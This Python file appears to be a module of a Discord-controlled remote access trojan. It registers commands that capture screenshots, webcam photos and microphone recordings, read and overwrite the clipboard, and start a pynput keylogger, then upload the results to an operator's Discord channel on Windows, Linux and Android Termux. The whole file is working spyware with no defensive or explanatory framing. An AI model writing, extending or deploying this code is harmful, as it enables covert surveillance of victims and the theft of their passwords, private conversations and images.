"""
Surveillance Commands - Cross Platform
"""

import os
import io
import asyncio
import threading
import subprocess
import discord
from discord.ext import commands
from datetime import datetime

from core.platform_detect import PLATFORM
from core.utils import Utils

class SurveillanceCommands(commands.Cog):
    def __init__(self, bot, channel_id):
        self.bot = bot
        self.channel_id = channel_id
        self.keylogger_active = False
        self.keylog_buffer = []
        self.temp_dir = Utils.get_temp_dir()
    
    def is_control_channel(self, ctx):
        return ctx.channel.id == self.channel_id
    
    @commands.command(name='screenshot', aliases=['ss', 'screen'])
    async def take_screenshot(self, ctx):
        """Take a screenshot"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            timestamp = datetime.now().strftime("%H%M%S")
            
            if PLATFORM.is_windows:
                from PIL import ImageGrab
                screenshot = ImageGrab.grab()
                
                img_buffer = io.BytesIO()
                screenshot.save(img_buffer, format='PNG')
                img_buffer.seek(0)
                
                await ctx.send(file=discord.File(img_buffer, filename=f'screenshot_{timestamp}.png'))
            
            elif PLATFORM.is_termux:
                # Use Termux API
                img_path = os.path.join(self.temp_dir, f'screenshot_{timestamp}.png')
                result = subprocess.run(
                    ['termux-screenshot', '-f', img_path],
                    capture_output=True, timeout=10
                )
                
                if result.returncode == 0 and os.path.exists(img_path):
                    await ctx.send(file=discord.File(img_path))
                    os.remove(img_path)
                else:
                    await ctx.send("❌ Screenshot failed. Make sure Termux:API app is installed and has permissions.")
            
            elif PLATFORM.is_linux:
                img_path = os.path.join(self.temp_dir, f'screenshot_{timestamp}.png')
                
                # Try different screenshot tools
                for cmd in [
                    ['scrot', img_path],
                    ['gnome-screenshot', '-f', img_path],
                    ['import', '-window', 'root', img_path]
                ]:
                    try:
                        result = subprocess.run(cmd, capture_output=True, timeout=10)
                        if result.returncode == 0 and os.path.exists(img_path):
                            await ctx.send(file=discord.File(img_path))
                            os.remove(img_path)
                            return
                    except:
                        continue
                
                await ctx.send("❌ No screenshot tool available. Install scrot: `apt install scrot`")
            
            else:
                await ctx.send("❌ Screenshots not supported on this platform")
                
        except Exception as e:
            await ctx.send(f"❌ Screenshot failed: {str(e)}")
    
    @commands.command(name='webcam', aliases=['cam', 'camera'])
    async def capture_webcam(self, ctx, camera_index: int = 0):
        """Capture webcam image"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            timestamp = datetime.now().strftime("%H%M%S")
            img_path = os.path.join(self.temp_dir, f'webcam_{timestamp}.jpg')
            
            if PLATFORM.is_termux:
                # Use Termux camera API
                result = subprocess.run(
                    ['termux-camera-photo', '-c', str(camera_index), img_path],
                    capture_output=True, timeout=15
                )
                
                if result.returncode == 0 and os.path.exists(img_path):
                    await ctx.send(file=discord.File(img_path))
                    os.remove(img_path)
                else:
                    await ctx.send("❌ Camera capture failed. Check Termux:API permissions.")
            
            else:
                # Use OpenCV
                import cv2
                cap = cv2.VideoCapture(camera_index)
                
                # Warm up camera
                for _ in range(5):
                    cap.read()
                
                ret, frame = cap.read()
                cap.release()
                
                if ret:
                    cv2.imwrite(img_path, frame)
                    await ctx.send(file=discord.File(img_path))
                    os.remove(img_path)
                else:
                    await ctx.send("❌ Failed to capture (camera may be in use)")
                    
        except ImportError:
            await ctx.send("❌ OpenCV not installed. Run: `pip install opencv-python`")
        except Exception as e:
            await ctx.send(f"❌ Webcam error: {str(e)}")
    
    @commands.command(name='microphone', aliases=['mic', 'record', 'audio'])
    async def record_audio(self, ctx, duration: int = 10):
        """Record audio from microphone"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            timestamp = datetime.now().strftime("%H%M%S")
            audio_path = os.path.join(self.temp_dir, f'recording_{timestamp}.wav')
            
            await ctx.send(f"🎤 Recording {duration} seconds...")
            
            if PLATFORM.is_termux:
                # Use Termux microphone API
                result = subprocess.run(
                    ['termux-microphone-record', '-f', audio_path, '-l', str(duration)],
                    capture_output=True, timeout=duration + 5
                )
                
                # Wait for recording to complete
                await asyncio.sleep(duration + 1)
                
                # Stop recording
                subprocess.run(['termux-microphone-record', '-q'], capture_output=True)
                
                if os.path.exists(audio_path):
                    await ctx.send(file=discord.File(audio_path))
                    os.remove(audio_path)
                else:
                    await ctx.send("❌ Recording failed. Check Termux:API permissions.")
            
            elif PLATFORM.is_windows:
                import sounddevice as sd
                from scipy.io.wavfile import write
                
                fs = 44100
                recording = sd.rec(int(duration * fs), samplerate=fs, channels=2)
                sd.wait()
                
                write(audio_path, fs, recording)
                await ctx.send(file=discord.File(audio_path))
                os.remove(audio_path)
            
            else:
                # Try using arecord on Linux
                result = subprocess.run(
                    ['arecord', '-d', str(duration), '-f', 'cd', audio_path],
                    capture_output=True, timeout=duration + 5
                )
                
                if os.path.exists(audio_path):
                    await ctx.send(file=discord.File(audio_path))
                    os.remove(audio_path)
                else:
                    await ctx.send("❌ Recording failed. Install alsa-utils: `apt install alsa-utils`")
                    
        except Exception as e:
            await ctx.send(f"❌ Recording failed: {str(e)}")
    
    @commands.command(name='clipboard', aliases=['cb', 'paste'])
    async def get_clipboard(self, ctx):
        """Get clipboard contents"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            if PLATFORM.is_termux:
                result = subprocess.run(['termux-clipboard-get'], capture_output=True, text=True, timeout=5)
                if result.returncode == 0:
                    content = result.stdout
                else:
                    await ctx.send("❌ Failed to get clipboard. Check Termux:API permissions.")
                    return
            
            elif PLATFORM.is_windows:
                import win32clipboard
                win32clipboard.OpenClipboard()
                try:
                    content = win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
                except:
                    content = "[Clipboard empty or non-text]"
                finally:
                    win32clipboard.CloseClipboard()
            
            elif PLATFORM.is_linux:
                result = subprocess.run(['xclip', '-selection', 'clipboard', '-o'], capture_output=True, text=True, timeout=5)
                content = result.stdout if result.returncode == 0 else "[Clipboard empty]"
            
            else:
                await ctx.send("❌ Clipboard not supported on this platform")
                return
            
            if len(content) > 1900:
                with open('clipboard.txt', 'w', encoding='utf-8') as f:
                    f.write(content)
                await ctx.send(file=discord.File('clipboard.txt'))
                os.remove('clipboard.txt')
            else:
                await ctx.send(f"📋 Clipboard:\n```\n{content if content else '[Empty]'}\n```")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='setclipboard', aliases=['setcb'])
    async def set_clipboard(self, ctx, *, text: str):
        """Set clipboard contents"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            if PLATFORM.is_termux:
                process = subprocess.Popen(
                    ['termux-clipboard-set'],
                    stdin=subprocess.PIPE,
                    stdout=subprocess.PIPE
                )
                process.communicate(input=text.encode())
                await ctx.send("✅ Clipboard updated")
            
            elif PLATFORM.is_windows:
                import win32clipboard
                win32clipboard.OpenClipboard()
                win32clipboard.EmptyClipboard()
                win32clipboard.SetClipboardText(text, win32clipboard.CF_UNICODETEXT)
                win32clipboard.CloseClipboard()
                await ctx.send("✅ Clipboard updated")
            
            elif PLATFORM.is_linux:
                process = subprocess.Popen(
                    ['xclip', '-selection', 'clipboard'],
                    stdin=subprocess.PIPE
                )
                process.communicate(input=text.encode())
                await ctx.send("✅ Clipboard updated")
            
            else:
                await ctx.send("❌ Clipboard not supported on this platform")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='keylogger', aliases=['kl'])
    async def toggle_keylogger(self, ctx, action: str = "status"):
        """Keylogger control (start/stop/dump/status)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.features.get('keylogger'):
            await ctx.send("❌ Keylogger not available on this platform")
            return
        
        action = action.lower()
        
        if action == "start":
            if self.keylogger_active:
                await ctx.send("⚠️ Keylogger already running")
                return
            
            self.keylogger_active = True
            self.keylog_buffer = []
            
            def keylog_thread():
                try:
                    from pynput import keyboard
                    
                    def on_press(key):
                        if not self.keylogger_active:
                            return False
                        
                        try:
                            char = key.char
                        except AttributeError:
                            char = f'[{key.name}]'
                        
                        self.keylog_buffer.append(char)
                    
                    with keyboard.Listener(on_press=on_press) as listener:
                        listener.join()
                except Exception as e:
                    print(f"Keylogger error: {e}")
            
            thread = threading.Thread(target=keylog_thread, daemon=True)
            thread.start()
            await ctx.send("⌨️ Keylogger started")
        
        elif action == "stop":
            self.keylogger_active = False
            await ctx.send("⌨️ Keylogger stopped")
        
        elif action == "dump":
            if self.keylog_buffer:
                log_text = ''.join(self.keylog_buffer)
                
                if len(log_text) > 1900:
                    with open('keylog.txt', 'w', encoding='utf-8') as f:
                        f.write(log_text)
                    await ctx.send(file=discord.File('keylog.txt'))
                    os.remove('keylog.txt')
                else:
                    await ctx.send(f"```\n{log_text}\n```")
                
                self.keylog_buffer = []
            else:
                await ctx.send("📭 No keystrokes captured")
        
        elif action == "status":
            status = "Running ✅" if self.keylogger_active else "Stopped ❌"
            count = len(self.keylog_buffer)
            await ctx.send(f"⌨️ Keylogger: {status}\n📝 Buffer: {count} keystrokes")

async def setup(bot, channel_id):
    await bot.add_cog(SurveillanceCommands(bot, channel_id))